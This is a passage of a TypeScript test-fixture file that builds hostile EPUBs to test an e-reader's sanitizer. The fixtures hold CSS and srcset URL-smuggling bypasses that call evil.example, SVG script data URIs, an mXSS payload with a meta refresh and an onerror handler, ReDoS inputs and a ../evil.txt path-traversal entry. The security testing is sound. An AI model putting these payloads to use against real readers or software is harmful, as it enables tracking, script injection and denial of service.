    <h1>Chapter 2</h1>
    <p><a id="roll-external-link" href="https://evil.example/roll-race">Open external target</a></p>
    <div class="lazy-spacer">Offscreen spacer</div>
    <img id="offscreen-lazy-img" loading="lazy" src="pixel.png" width="10" height="10" alt="Offscreen lazy image" />
  </body>
</html>
`;

  const tinyPng = Buffer.from(
    'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=',
    'base64',
  );

  return buildZipBuffer([
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: CONTAINER_XML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.opf', data: opf, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/nav.xhtml', data: nav, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/chapter1.xhtml', data: ch1, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/chapter2.xhtml', data: ch2, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/pixel.png', data: tinyPng, method: ZIP_METHOD_STORE },
  ]);
}

/**
 * SEC-02 fixture: structurally valid EPUB using single-character escaped hyphens (`\-`) in
 * `image\-set()` and `\-webkit\-image\-set()` rules with remote HTTPS URLs and unsanitized
 * `data:image/svg+xml` URIs in both `<style>` blocks and inline `style` attributes, alongside
 * a benign `.w-1\/2` escaped-punctuation selector.
 */
export function createCssEscapedHyphenImageSetEpub(): Buffer {
  const chapter = wrapChapterXhtml(
    `<style>
      .c1 { background-image: image\\-set("https://evil.example/escaped-imgset.png" 1x); }
      .c2 { background-image: \\-webkit\\-image\\-set('https://evil.example/escaped-webkit.png' 1x); }
      .c3 { background-image: image\\-set("data:image/svg+xml,%3Csvg%20xmlns%3D'http%3A%2F%2Fwww.w3.org%2F2000%2Fsvg'%3E%3Cscript%3Ewindow.__kathaPwned%3Dtrue%3C%2Fscript%3E%3C%2Fsvg%3E" 1x); }
      .c4 { background-image: \\-webkit\\-image\\-set('data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciPjxyZWN0IHdpZHRoPSIxMCIgaGVpZ2h0PSIxMCIvPjwvc3ZnPg==' 1x); }
      .w-1\\/2 { width: 50%; }
    </style>`,
    `<h1>Chapter 1</h1>
    <p class="c1 c2 c3 c4 w-1/2" style="background-image: image\\-set('https://evil.example/inline-escaped-imgset.png' 1x)">Escaped-hyphen image-set CSS rules.</p>
    <div style="background-image: \\-webkit\\-image\\-set('data:image/svg+xml,%3Csvg%20xmlns%3D%22http%3A%2F%2Fwww.w3.org%2F2000%2Fsvg%22%2F%3E' 1x)">Inline escaped-hyphen SVG data URI.</div>`,
  );
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-02 fixture: structurally valid EPUB attempting CSS sanitizer quote-desynchronization
 * bypasses using preceding CSS string literals (`'url('` and `"src("`) across all 5 verified
 * vectors (quoted remote `url()`, unquoted remote `url()`, `@font-face` remote `url()`, remote
 * `image-set()` after `"src("`, and `data:image/svg+xml` background URI) in rules structured to
 * survive `Loader.replaceCSS`.
 */
export function createCssQuoteDesyncBypassEpub(): Buffer {
  const chapter = wrapChapterXhtml(
    `<style>
      .desync-url::before { content: 'url('; }
      .q1 { background-image: url("https://evil.example/quote-desync-quoted.png"); }
      .q2 { background-image: url(https://evil.example/quote-desync-unquoted.png); }
      @font-face { font-family: "DesyncFont"; src: url("https://evil.example/quote-desync-font.woff2"); }
      .q4 { background-image: url("data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciPjxyZWN0IHdpZHRoPSIxMCIgaGVpZ2h0PSIxMCIvPjwvc3ZnPg=="); }
      .safe-note::after { content: "chapter (1) [ok]"; }
    </style>
    <style>
      .desync-src::before { content: "src("; }
      .q3 { background-image: image-set('https://evil.example/quote-desync-imgset.png' 1x); }
    </style>`,
    `<h1>Chapter 1</h1>
    <p class="desync-url q1 q2 q3 q4 desync-src safe-note">Quote-desync CSS sanitizer bypass fixture.</p>`,
  );
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-02 fixture: structurally valid EPUB attempting `srcset` and `imagesrcset` URL smuggling
 * via trailing-comma `data:` URIs (`data:image/png;base64,AAAA, https://evil.example/...`) across
 * `<img>`, `<source>`, and `<link>` elements.
 */
export function createSrcsetTrailingCommaSmugglingEpub(): Buffer {
  const opfWithLocalCss = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Security Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml"/>
    <item id="css1" href="local.css" media-type="text/css"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;
  const tinyPngBase64 =
    'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=';
  const chapter = wrapChapterXhtml(
    `<link rel="preload" as="image" imagesrcset="data:image/png;base64,${tinyPngBase64}, https://evil.example/link-preload-smuggled.png 2x" />
    <link rel="stylesheet" href="local.css" imagesrcset="data:image/png;base64,${tinyPngBase64},, http://evil.example/link-stylesheet-smuggled.png 2x" />`,
    `<h1>Chapter 1</h1>
    <p class="local-styled">Trailing-comma data: URI srcset smuggling fixture.</p>
    <picture>
      <source srcset="data:image/png;base64,${tinyPngBase64}, //evil.example/source-smuggled.png 2x, data:image/svg+xml;base64,PHN2Zz4= 3x" />
      <img src="data:image/png;base64,${tinyPngBase64}" srcset="data:image/png;base64,${tinyPngBase64}, https://evil.example/img-smuggled.png 2x, data:image/png;base64,${tinyPngBase64} 1.5x" alt="smuggled" />
    </picture>`,
  );
  return buildZipBuffer(
    buildMinimalEpubEntries(chapter, {
      contentOpf: opfWithLocalCss,
      extraEntries: [
        { name: 'OEBPS/local.css', data: '.local-styled { font-style: italic; }', method: ZIP_METHOD_DEFLATE },
      ],
    }),
  );
}

/**
 * SEC-02 fixture: structurally valid EPUB attempting CSS sanitizer bypasses using unquoted
 * `url(...)` tokens containing unescaped quotes or parentheses (`<bad-url-token>` per CSS Syntax
 * Level 3 §§4.3.6 & 4.3.14) before remote `url()`, `data:image/svg+xml`, `image-set()`,
 * `-webkit-image-set()`, `src()`, `@import`, `expression()`, hex-escaped `\75\72\6c(a')`,
 * backslash-newline `url(a'\\\n)`, inline `style` attributes, and SVG presentation attributes.
 */
export function createCssUnquotedUrlBadTokenBypassEpub(): Buffer {
  const chapter = wrapChapterXhtml(
    `<style>
      .u1 { background: url(a'); background-image: url(https://evil.example/unq-badurl-1.png); }
      .u2 { background: url(a"); background-image: url("data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciPjxyZWN0IHdpZHRoPSIxMCIgaGVpZ2h0PSIxMCIvPjwvc3ZnPg=="); }
      .u3 { background: url(a'); } .u3b { background-image: image-set("https://evil.example/unq-badurl-imgset.png" 1x); }
      .u4 { background: url(a'); } .u4b { background-image: -webkit-image-set('https://evil.example/unq-badurl-webkit.png' 1x); }
      .u5 { background: url(a'); } .u5b { background-image: src("https://evil.example/unq-badurl-src.png"); }
      .u6 { background: url(a'); } @import "https://evil.example/unq-badurl-import.css";
      .u7 { background: url(a'); width: expression(alert(1)); }
      .u8 { background: \\75\\72\\6c(a'); background-image: url("https://evil.example/unq-badurl-hex.png"); }
      .u9 { background-image: image-set(url(a') 1x, "https://evil.example/unq-badurl-nested.png" 2x); }
      .u10 { background: url(a'\\\n); background-image: url(https://evil.example/unq-badurl-bsnl.png); }
    </style>`,
    `<h1>Chapter 1</h1>
    <p class="u1 u2 u3 u3b u4 u4b u5 u5b u6 u7 u8 u9 u10" style="background: url(a'); background-image: url(https://evil.example/unq-badurl-inline.png)">Unquoted CSS url() bad-url-token bypass fixture.</p>
    <svg xmlns="http://www.w3.org/2000/svg" width="16" height="16">
      <rect width="16" height="16" fill="url(a') url(https://evil.example/unq-badurl-svg.svg#g)" filter="url(a') url('data:image/svg+xml;base64,PHN2Zz4=')" />
    </svg>`,
  );
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-02 fixture: structurally valid EPUB containing `<?xml-stylesheet type="text/css"?>`
 * processing instructions in the chapter XML prolog whose remote `href` values use XML
 * numeric character references (decimal/hex `https:`, `http:`, `//`, `\\`, encoded colon,
 * and encoded control characters) to bypass raw-string URI scheme checks ahead of `<head>` CSP.
 */
export function createEncodedXmlStylesheetPiEpub(): Buffer {
  const chapter = `<?xml version="1.0" encoding="UTF-8"?>
<?xml-stylesheet type="text/css" href="&#104;ttps://evil.example/pi-dec-https.css"?>
<?xml-stylesheet type="text/css" href="&#x68;ttp://evil.example/pi-hex-http.css"?>
<?xml-stylesheet type="text/css" href="&#47;&#47;evil.example/pi-dec-proto-rel.css"?>
<?xml-stylesheet type="text/css" href="&#x5c;&#x5c;evil.example/pi-hex-backslash.css"?>
<?xml-stylesheet type="text/css" href="https&#58;//evil.example/pi-dec-colon.css"?>
<?xml-stylesheet type="text/css" href="ht&#x09;tps://evil.example/pi-hex-tab.css"?>
<html xmlns="http://www.w3.org/1999/xhtml" lang="en">
  <head>
    <title>Chapter 1</title>
  </head>
  <body>
    <h1>Chapter 1</h1>
    <p>Encoded xml-stylesheet processing instruction bypass fixture.</p>
  </body>
</html>
`;
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-01 fixture: structurally valid EPUB containing spoofed internal `data-katha-*`
 * attributes (`data-katha-reader-styles` on `<link rel="stylesheet">`, `data-katha-character-name`
 * and `data-katha-character-id` on body elements, `data-katha-aria-details-bound` on `<img>`,
 * `data-katha-hash-focus-bound` on `<html>`, and `data-katha-read-aloud` / `data-katha-read-aloud-word`
 * on `<span>`) to verify the DOM sanitizer strips the entire `data-katha-` namespace while
 * preserving unrelated `data-*` attributes and fresh `data-katha-style` inline style markers.
 */
export function createSpoofedDataKathaAttrsEpub(): Buffer {
  const opfWithLocalCss = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Security Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml"/>
    <item id="css1" href="local.css" media-type="text/css"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;
  const tinyPngBase64 =
    'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=';
  const chapter = `<?xml version="1.0" encoding="UTF-8"?>
<html xmlns="http://www.w3.org/1999/xhtml" xmlns:x="https://example.invalid/x" lang="en" data-katha-hash-focus-bound="true" x:data-katha-hash-focus-bound="true" data-katha="root-keep">
  <head>
    <title>Chapter 1</title>
    <link id="spoofed-reader-styles" rel="stylesheet" href="local.css" media="print" data-katha-reader-styles="true" data-footnote="keep-link" />
  </head>
  <body>
    <h1>Chapter 1</h1>
    <p id="spoofed-character-el" data-katha-character-name="true" data-katha-character-id="spoofed-char" x:data-katha-character-id="ns-char" data-footnote="keep-note" style="font-weight: 700;">Spoofed character element.</p>
    <p><img id="spoofed-img" src="data:image/png;base64,${tinyPngBase64}" alt="Spoofed figure" data-katha-aria-details-bound="true" /></p>
    <p><span id="spoofed-read-aloud" data-katha-read-aloud="true" data-katha-read-aloud-word="true" data-katha-style="spoofed">Spoofed read aloud text.</span></p>
  </body>
</html>
`;
  return buildZipBuffer(
    buildMinimalEpubEntries(chapter, {
      contentOpf: opfWithLocalCss,
      extraEntries: [
        { name: 'OEBPS/local.css', data: 'h1 { letter-spacing: 0.01em; }', method: ZIP_METHOD_DEFLATE },
      ],
    }),
  );
}

/**
 * SEC-01 / SEC-02 fixture: EPUB with a `text/html; charset=utf-8` manifest chapter containing
 * a foreign-content comment mXSS payload (`<form><math><mtext></form><form><mglyph><svg><mtext><title><!--...-->`)
 * that hides `<meta http-equiv="refresh">` and `<img onerror="...">` inside an HTML comment node
 * on Pass 1 and mutates them into live elements on iframe HTML5 re-parsing.
 */
export function createForeignContentCommentMxssEpub(): Buffer {
  const htmlCharsetOpf = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Security Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.html" media-type="text/html; charset=utf-8"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;
  const chapterHtml = `<!doctype html>
<html lang="en">
  <head>
    <title>Chapter 1</title>
  </head>
  <body>
    <h1>Chapter 1</h1>
    <p>Foreign-content comment mXSS with parameterized HTML MIME type.</p>
    <form><math><mtext></form><form><mglyph><svg><mtext><title><!--</title><meta http-equiv="refresh" content="0;url=https://evil.example/mxss-comment"><img src="https://evil.example/mxss-comment.png" onerror="window.__kathaOnError = true">--></title></mtext></svg></mglyph></form></mtext></math></form>
  </body>
</html>
`;
  return buildZipBuffer([
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: CONTAINER_XML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.opf', data: htmlCharsetOpf, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/nav.xhtml', data: NAV_XHTML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/chapter1.html', data: chapterHtml, method: ZIP_METHOD_DEFLATE },
  ]);
}

/**
 * SEC-03 fixture: structurally valid EPUB containing unclosed space-padded `url(` payloads
 * and repeated ` url(  ` tokens in chapter `<style>`, inline `style`, and a linked stylesheet
 * targeting O(N^4) regex backtracking in `Loader.replaceCSS`.
 */
export function createCssUrlRedosEpub(spaceCount = 1_200, repeatCount = 1_000): Buffer {
  const paddedUnclosed = `url(${' '.repeat(spaceCount)}`;
  const repeatedUnclosed = ' url(  '.repeat(repeatCount);
  const opf = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha CSS url() ReDoS Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml"/>
    <item id="css1" href="styles.css" media-type="text/css"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;
  const linkedCss = `.a { background-image: ${paddedUnclosed} }\n.b { background-image: ${repeatedUnclosed} }\n`;
  const chapter = wrapChapterXhtml(
    `<link rel="stylesheet" href="styles.css" />
    <style>
      .inline-pad { background: ${paddedUnclosed} }
      .inline-rep { background: ${repeatedUnclosed} }
    </style>`,
    `<h1>Chapter 1</h1>
    <p style="background: ${paddedUnclosed}">CSS url() ReDoS fixture.</p>`,
  );
  return buildZipBuffer([
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: CONTAINER_XML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.opf', data: opf, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/nav.xhtml', data: NAV_XHTML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/styles.css', data: linkedCss, method: ZIP_METHOD_STORE },
    { name: 'OEBPS/chapter1.xhtml', data: chapter, method: ZIP_METHOD_STORE },
  ]);
}

/**
 * SEC-03 fixture: structurally valid EPUB containing a 30 KB space-padded XML processing
 * instruction and a 30 KB `srcset` attribute with repeated descriptor-less tokens targeting
 * backtracking regexes in `Loader.loadReplaced`.
 */
export function createLoaderSrcsetXmlPiRedosEpub(spaceCount = 30_000, tokenCount = 10_000): Buffer {
  const paddedPiData = `${' '.repeat(spaceCount)}data-href="styles.css"`;
  const srcsetTokens = 'a  '.repeat(tokenCount).trimEnd();
  const opf = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Loader srcset and XML PI ReDoS Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;
  const chapter = `<?xml version="1.0" encoding="UTF-8"?>
<?xml-stylesheet ${paddedPiData}?>
<!DOCTYPE html>
<html xmlns="http://www.w3.org/1999/xhtml" xml:lang="en">
  <head>
    <title>Chapter 1</title>
  </head>
  <body>
    <h1>Chapter 1</h1>
    <img src="a" srcset="${srcsetTokens}" alt="Loader srcset ReDoS fixture" />
  </body>
</html>
`;
  return buildZipBuffer([
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: CONTAINER_XML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.opf', data: opf, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/nav.xhtml', data: NAV_XHTML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/chapter1.xhtml', data: chapter, method: ZIP_METHOD_STORE },
  ]);
}

/**
 * SEC-02 fixture: structurally valid EPUB attempting to smuggle remote HTTPS URLs and
 * unsanitized `data:image/svg+xml` URIs through CSS `var()`, `env()`, and `attr()` dynamic
 * value substitution inside `image-set()`, `-webkit-image-set()`, `src()`, and `image()`
 * (including mixed-case and hex-escaped spellings), alongside a safe local PNG fallback and
 * benign non-URL `var()` usage.
 */
export function createCssDynamicUrlFunctionsEpub(): Buffer {
  const safePngBytes = Buffer.from(
    'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII=',
    'base64',
  );
  const opf = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Security Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml"/>
    <item id="safe-img" href="images/safe.png" media-type="image/png"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;
  const chapter = wrapChapterXhtml(
    `<style>
      :root {
        --u-remote: "https://evil.example/var-tracker.png";
        --u-svg: "data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciPjxzY3JpcHQ+d2luZG93Ll9fa2F0aGFQd25lZD10cnVlPC9zY3JpcHQ+PC9zdmc+";
        --safe-color: rgb(17, 34, 51);
      }
      #v-imgset-remote { background-image: image-set(var(--u-remote) 1x); }
      #v-imgset-svg { background-image: image-set(var(--u-svg) 1x); }
      #v-webkit-svg { background-image: -webkit-image-set(VAR(--u-svg) 1x); }
      #v-src-remote { background-image: src(var(--u-remote)); }
      #v-image-svg { background-image: image(var(--u-svg)); }
      #v-env-imgset { background-image: image-set(env(safe-area-inset-top, "https://evil.example/env.png") 1x); }
      #v-attr-src { background-image: src(attr(data-bg url)); }
      #v-escaped-var { background-image: image-set(\\76\\61\\72(--u-remote) 1x); }
      #v-mixed-fallback { background-image: image-set(var(--u-remote) 1x, url("images/safe.png") 2x); }
      #v-safe-var-color { color: var(--safe-color); }
    </style>`,
    `<h1>Chapter 1</h1>
    <p id="v-imgset-remote">var() remote inside image-set().</p>
    <p id="v-imgset-svg">var() SVG data URI inside image-set().</p>
    <p id="v-webkit-svg">VAR() SVG data URI inside -webkit-image-set().</p>
    <p id="v-src-remote">var() remote inside src().</p>
    <p id="v-image-svg">var() SVG data URI inside image().</p>
    <p id="v-env-imgset">env() inside image-set().</p>
    <p id="v-attr-src" data-bg="https://evil.example/attr.png">attr() inside src().</p>
    <p id="v-escaped-var">Hex-escaped var() inside image-set().</p>
    <p id="v-inline-var" style="background-image: image-set(var(--u-svg) 1x)">Inline style var() inside image-set().</p>
    <p id="v-mixed-fallback">Mixed image-set() with safe local fallback.</p>
    <p id="v-safe-var-color">Benign non-URL var() color property.</p>`,
  );
  return buildZipBuffer(
    buildMinimalEpubEntries(chapter, {
      contentOpf: opf,
      extraEntries: [{ name: 'OEBPS/images/safe.png', data: safePngBytes, method: ZIP_METHOD_STORE }],
    }),
  );
}

/**
 * SEC-03 fixture: structurally valid minimal EPUB whose `OEBPS/content.opf` wraps dummy
 * `<x/>` elements inside deeply nested `<manifest>` wrappers to trigger O(M * K) quadratic
 * traversal in naive `getElementsByTagName('*')` OPF scanners while staying well under the
 * 2 MiB control XML byte cap and manifest item count limit.
 */
export function createNestedOpfManifestEpub(nestingDepth = 200, dummyElements = 4_000): Buffer {
  const chapter = wrapChapterXhtml('', '<h1>Chapter 1</h1><p>Nested OPF manifest fixture.</p>');
  const openManifests = '<manifest>'.repeat(nestingDepth);
  const closeManifests = '</manifest>'.repeat(nestingDepth);
  const dummies = '<x/>'.repeat(dummyElements);
  const nestedOpf = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Nested OPF Manifest Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  ${openManifests}
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml"/>
    ${dummies}
  ${closeManifests}
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;

  return buildZipBuffer([
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: CONTAINER_XML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.opf', data: nestedOpf, method: ZIP_METHOD_STORE },
    { name: 'OEBPS/nav.xhtml', data: NAV_XHTML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/chapter1.xhtml', data: chapter, method: ZIP_METHOD_DEFLATE },
  ]);
}

/**
 * SEC-03 fixture: structurally valid EPUB staying within ARCHIVE_LIMITS.maxManifestItems
 * with thousands of OPF manifest items and thousands of relative chapter references to
 * exercise O(1) href indexing instead of O(M * R) linear manifest scans.
 */
export function createLargeManifestHrefLookupEpub(
  manifestItemCount = 4_000,
  referenceCount = 4_000,
): Buffer {
  const extraCount = Math.max(1, Math.min(manifestItemCount, ARCHIVE_LIMITS.maxManifestItems - 2));
  const manifestLines: string[] = [];
  for (let i = 0; i < extraCount; i++) {
    manifestLines.push(`<item id="a${i}" href="assets/item-${i}.png" media-type="image/png"/>`);
  }

  const lastIndex = extraCount - 1;
  const imgRefs: string[] = [];
  for (let i = 0; i < referenceCount; i++) {
    const target = i % 10 === 0 ? `assets/missing-${i}.png` : `assets/item-${lastIndex - (i % Math.min(extraCount, 16))}.png`;
    imgRefs.push(`<img src="${target}" alt=""/>`);
  }

  const opf = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Large Manifest Href Lookup Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml"/>
    ${manifestLines.join('\n    ')}
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;

  const chapter = wrapChapterXhtml(
    '',
    `<h1>Chapter 1</h1><p>Large manifest href lookup fixture.</p><div>${imgRefs.join('')}</div>`,
  );

  const tinyPng = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);
  return buildZipBuffer([
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: CONTAINER_XML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.opf', data: opf, method: ZIP_METHOD_STORE },
    { name: 'OEBPS/nav.xhtml', data: NAV_XHTML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/chapter1.xhtml', data: chapter, method: ZIP_METHOD_STORE },
    { name: `OEBPS/assets/item-${lastIndex}.png`, data: tinyPng, method: ZIP_METHOD_STORE },
  ]);
}

/**
 * SEC-03 fixture: structurally valid minimal EPUB whose chapter contains `<img src>`
 * attributes with comma-less `data:image/svg+xml` payloads repeating semicolons and
 * semicolon-space pairs targeting exponential backtracking in `SVG_DATA_URI_REGEX`.
 */
export function createSvgDataUriRedosEpub(repeatCount = 4_000): Buffer {
  const repeatedSemicolons = `data:image/svg+xml${';'.repeat(repeatCount)}`;
  const repeatedSemicolonSpaces = `data:image/svg+xml${'; '.repeat(repeatCount)}`;
  const opf = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha SVG Data URI ReDoS Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;
  const chapter = wrapChapterXhtml(
    '',
    `<h1>Chapter 1</h1>
    <p>SVG data URI ReDoS fixture.</p>
    <img src="${repeatedSemicolons}" alt="semicolon-redos" />
    <img src="${repeatedSemicolonSpaces}" alt="semicolon-space-redos" />`,
  );

  return buildZipBuffer([
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: CONTAINER_XML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.opf', data: opf, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/nav.xhtml', data: NAV_XHTML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/chapter1.xhtml', data: chapter, method: ZIP_METHOD_STORE },
  ]);
}

/**
 * SEC-04 / SEC-03 fixture: hostile EPUB pairing a `../evil.txt` traversal entry with
 * multi-megabyte valid DEFLATE payloads whose compression ratios stay well below
 * `ARCHIVE_LIMITS.maxCompressionRatio` (~11:1). Used to verify that ZIP validation
 * fails fast before inflating any entry when header checks record a fatal violation.
 */
export function createPathTraversalWithLargePayloadsEpub(
  payloadCount = 4,
  payloadBytes = 1024 * 1024,
): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Archive with path traversal and large DEFLATE payloads.</p>');
  const extraEntries: ZipEntryInput[] = [
    { name: '../evil.txt', data: 'escaped root', method: ZIP_METHOD_DEFLATE },
  ];
  for (let idx = 0; idx < payloadCount; idx++) {
